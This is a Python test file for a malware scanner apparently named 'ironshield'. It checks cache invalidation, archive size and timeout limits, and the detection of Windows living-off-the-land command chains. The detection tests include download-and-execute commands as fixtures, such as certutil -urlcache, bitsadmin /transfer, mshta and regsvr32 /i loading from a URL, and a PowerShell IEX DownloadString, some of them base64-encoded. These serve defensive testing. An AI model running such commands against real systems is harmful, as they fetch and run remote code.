from __future__ import annotations

import base64
import io
import tarfile
import tempfile
import threading
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import Mock, patch

from ironshield.cache import ScanCache
from ironshield.evaluation import fixture_bytes
from ironshield.scanner import ArchiveLimits, MalwareRiskScanner, ScanCancelled, ScannerConfig
from ironshield.signature import SignatureInfo
from ironshield.static_rules import analyze_static_rules


class ScannerHardeningTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name)

    def scanner(self, **options):
        return MalwareRiskScanner(ScannerConfig(use_signature_check=False, suspicious_path_markers=(), **options),
                                  cache=ScanCache(self.root / "cache.json"))

    def test_changed_inspection_depth_rescans_unchanged_file(self):
        path = self.root / "note.txt"
        path.write_text("Ordinary document with more than eight bytes", encoding="utf-8")
        scanner = self.scanner(max_static_analysis_bytes=8)
        self.assertEqual(scanner.scan_file(path).inspection_status, "partial")
        self.assertTrue(scanner.scan_file(path).cached)
        scanner.config.max_static_analysis_bytes = 100
        fresh = scanner.scan_file(path)
        self.assertFalse(fresh.cached)
        self.assertEqual(fresh.inspection_status, "completed")

    def test_nested_archive_limit_change_invalidates_shared_disk_cache(self):
        path = self.root / "bundle.zip"
        path.write_bytes(fixture_bytes({"entries": [{"name": "note.txt", "text": "Ordinary text"}]}))
        first = self.scanner(archive_limits=ArchiveLimits(max_entry_scan_size=1))
        self.assertEqual(first.scan_file(path).inspection_status, "partial")
        second = self.scanner()
        fresh = second.scan_file(path)
        self.assertFalse(fresh.cached)
        self.assertEqual(fresh.inspection_status, "completed")

    def test_signature_setting_change_requires_actual_verification(self):
        from test_static_analysis import build_pe
        path = self.root / "utility.exe"
        path.write_bytes(build_pe())
        scanner = self.scanner()
        scanner.scan_file(path)
        checker = Mock()
        checker.check.return_value = SignatureInfo(True, "Valid", "fixture publisher")
        scanner.signature_checker = checker
        scanner.config.use_signature_check = True
        fresh = scanner.scan_file(path)
        self.assertFalse(fresh.cached)
        self.assertEqual(fresh.signature_status, "Valid")
        checker.check.assert_called_once_with(path)

    def test_equivalent_set_order_keeps_cache_while_rule_setting_change_invalidates(self):
        path = self.root / "hello.ps1"
        path.write_text("Write-Host hello", encoding="utf-8")
        first = self.scanner()
        first.scan_file(path)
        second = self.scanner(suspicious_extensions=set(reversed(sorted(first.config.suspicious_extensions))))
        self.assertTrue(second.scan_file(path).cached)
        second.config.suspicious_extensions.remove(".ps1")
        self.assertFalse(second.scan_file(path).cached)

    def test_known_clean_scoring_cannot_poison_normal_cache(self):
        import hashlib
        path = self.root / "hello.ps1"
        path.write_text("Write-Host hello", encoding="utf-8")
        trusted = self.scanner(known_clean_hashes={hashlib.sha256(path.read_bytes()).hexdigest()})
        self.assertEqual(trusted.scan_file(path).risk_score, 10)
        normal = self.scanner().scan_file(path)
        self.assertFalse(normal.cached)
        self.assertEqual(normal.risk_score, 18)

    def test_oversized_archive_is_rejected_before_open(self):
        path = self.root / "large.zip"
        path.write_bytes(b"x" * 65)
        scanner = self.scanner(archive_limits=ArchiveLimits(max_input_size=64))
        with patch.object(Path, "open", side_effect=AssertionError("must not open oversized input")):
            reasons, children = scanner._scan_archive_path(path)
        self.assertEqual(reasons[0].code, "archive_input_size_limit")
        self.assertFalse(children)
        finding = scanner.scan_file(path)
        self.assertEqual(finding.inspection_status, "partial")
        self.assertFalse(finding.is_suspicious)

    def test_growing_archive_reads_at_most_limit_plus_one(self):
        scanner = self.scanner(archive_limits=ArchiveLimits(max_input_size=64))
        stream = io.BytesIO(b"x" * 200)
        handle = Mock(wraps=stream)
        handle.__enter__ = Mock(return_value=handle)
        handle.__exit__ = Mock(return_value=False)
        with patch.object(Path, "stat", return_value=SimpleNamespace(st_size=1)), patch.object(Path, "open", return_value=handle):
            reasons, _ = scanner._scan_archive_path(Path("growing.zip"))
        self.assertEqual(stream.tell(), 65)
        self.assertEqual(reasons[0].code, "archive_input_size_limit")

    def test_archive_read_obeys_cancellation_between_chunks(self):
        scanner = self.scanner(archive_limits=ArchiveLimits(max_input_size=2 * 1024 * 1024))
        event = threading.Event()
        def read(size):
            event.set()
            return b"x" * size
        handle = Mock()
        handle.read.side_effect = read
        handle.__enter__ = Mock(return_value=handle)
        handle.__exit__ = Mock(return_value=False)
        with patch.object(Path, "stat", return_value=SimpleNamespace(st_size=1)), patch.object(Path, "open", return_value=handle):
            with self.assertRaises(ScanCancelled):
                scanner._scan_archive_path(Path("input.zip"), event)
        self.assertEqual(handle.read.call_count, 1)

    def test_input_limit_applies_to_archive_bytes_too(self):
        scanner = self.scanner(archive_limits=ArchiveLimits(max_input_size=16))
        finding = scanner.scan_bytes(b"x" * 17, "inner.zip", "inner.zip")
        self.assertEqual(finding.inspection_status, "partial")
        self.assertIn("archive_input_size_limit", {reason.code for reason in finding.reasons})

    def test_archive_read_timeout_prevents_reading_contents(self):
        scanner = self.scanner()
        path = self.root / "input.zip"
        path.write_bytes(b"harmless")
        with patch("ironshield.scanner.time.monotonic", side_effect=[0, 100]):
            reasons, _ = scanner._scan_archive_path(path)
        self.assertEqual(reasons[0].code, "archive_timeout_limit")

    def test_unsupported_zip_entry_preserves_other_detections_and_reports_gap(self):
        import zipfile
        data = fixture_bytes({"entries": [
            {"name": "example.cmd", "text": "mshta.exe https://example.invalid/test"},
            {"name": "word/_rels/settings.xml.rels", "text": "harmless unsupported relationship"},
        ]})
        original = zipfile.ZipFile.open
        def open_entry(archive, name, *args, **kwargs):
            if (name.filename if hasattr(name, "filename") else name).endswith(".rels"):
                raise NotImplementedError("unsupported compression fixture")
            return original(archive, name, *args, **kwargs)
        with patch.object(zipfile.ZipFile, "open", new=open_entry):
            finding = self.scanner().scan_bytes(data, "bundle.zip", "bundle.zip")
        self.assertTrue(finding.is_suspicious)
        self.assertEqual(finding.inspection_status, "partial")
        self.assertIn("living_off_land_chain", {r.code for child in finding.children for r in child.reasons})

    def test_tar_limit_does_not_require_eager_member_enumeration(self):
        stream = io.BytesIO()
        with tarfile.open(fileobj=stream, mode="w") as archive:
            for name in ("one.txt", "two.txt"):
                info = tarfile.TarInfo(name)
                info.size = 5
                archive.addfile(info, io.BytesIO(b"hello"))
        with patch.object(tarfile.TarFile, "getmembers", side_effect=AssertionError("eager enumeration")):
            finding = self.scanner(archive_limits=ArchiveLimits(max_file_count=1)).scan_bytes(stream.getvalue(), "bundle.tar", "bundle.tar")
        self.assertIn("archive_file_count_limit", {reason.code for reason in finding.reasons})


class CommandChainTests(unittest.TestCase):
    def codes(self, data, name="sample.bin"):
        if isinstance(data, str):
            data = data.encode("utf-8")
        return {reason.code for reason in analyze_static_rules(data, name).reasons}

    def test_unrelated_binary_strings_do_not_form_command_chain(self):
        for data in (b"certutil.exe\x00https://example.invalid/help", b"bitsadmin\x00certutil", b"powershell\x00Invoke-Expression\x00DownloadString\x00https://example.invalid"):
            codes = self.codes(data)
            self.assertNotIn("living_off_land_chain", codes)
            self.assertNotIn("embedded_script", codes)

    def test_utility_names_and_help_text_alone_do_not_trigger(self):
        for text in ("certutil.exe -help", "bitsadmin.exe /?", "Documentation references bitsadmin and certutil.", "iexplorer connects to https://example.invalid"):
            self.assertNotIn("living_off_land_chain", self.codes(text))
            self.assertNotIn("embedded_script", self.codes(text))

    def test_utility_with_connected_arguments_still_triggers(self):
        examples = [
            "certutil.exe -urlcache -split -f https://example.invalid/sample.bin sample.bin",
            '"C:\\Windows\\System32\\bitsadmin.exe" /transfer test https://example.invalid/sample.bin sample.bin',
            "mshta.exe https://example.invalid/test",
            "regsvr32.exe /s /i:https://example.invalid/test scrobj.dll",
            "wmic process call create example.exe",
        ]
        for text in examples:
            with self.subTest(text=text):
                self.assertIn("living_off_land_chain", self.codes(text))
                self.assertIn("living_off_land_chain", self.codes(text.encode("utf-16le")))

    def test_script_continuation_preserves_chain_without_joining_separate_lines(self):
        self.assertIn("living_off_land_chain", self.codes("bitsadmin ^\n /transfer test https://example.invalid/a a", "sample.cmd"))
        self.assertNotIn("living_off_land_chain", self.codes("bitsadmin /?\n# /transfer test https://example.invalid/a a", "sample.cmd"))
        self.assertIn("embedded_script", self.codes("IEX `\n (New-Object Net.WebClient).DownloadString('https://example.invalid/test')", "sample.ps1"))

    def test_decoded_command_is_inspected_as_its_own_unit(self):
        command = "bitsadmin /transfer test https://example.invalid/a a"
        token = base64.b64encode(command.encode("utf-16le")).decode("ascii")
        self.assertIn("living_off_land_chain", self.codes("powershell -EncodedCommand " + token, "sample.cmd"))


if __name__ == "__main__":
    unittest.main()
